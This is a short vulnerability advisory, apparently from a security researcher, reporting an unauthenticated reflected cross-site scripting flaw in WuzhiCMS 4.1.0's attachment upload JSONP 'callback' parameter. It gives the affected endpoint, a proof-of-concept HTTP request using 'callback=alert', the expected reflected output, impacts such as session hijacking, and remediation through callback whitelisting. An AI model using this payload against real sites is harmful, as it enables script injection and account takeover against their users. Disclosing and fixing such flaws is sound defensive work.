# WuzhiCMS 4.1.0 — JSONP Callback XSS (VULN-017)

| Field | Value |
|-------|-------|
| **Vendor** | WuzhiCMS / 五指 CMS |
| **Product** | WuzhiCMS |
| **Version** | 4.1.0 (and likely earlier) |
| **Type** | Cross Site Scripting (CWE-79) |
| **Authentication** | None (unauthenticated) |

## Summary

The attachment upload module reflects the `callback` query parameter in a JSONP-style response without validation. An unauthenticated attacker can inject arbitrary JavaScript via the callback name.

## Affected endpoint

```
GET /index.php?m=attachment&f=index&v=upload&action=config&callback=PAYLOAD
```

## Proof of Concept

```http
GET /index.php?m=attachment&f=index&v=upload&action=config&callback=alert HTTP/1.1
Host: TARGET
Accept: */*
Connection: close
```

**Expected:** Response body starts with `alert({` — the callback name is reflected directly.

**Example payload:** `callback=alert` or `callback=evilFunction`

## Impact

Reflected XSS in the context of the victim site. Can be used for session hijacking, phishing, or chaining with other issues when a user visits a crafted URL.

## Remediation

- Whitelist allowed callback names or remove JSONP support.
- Encode/validate `callback` against `[a-zA-Z0-9_.]` only.

## References

- Verified on WuzhiCMS 4.1.0 (2026-05-29)
- Full PoC report: `POC_VERIFICATION_REPORT.md` §6
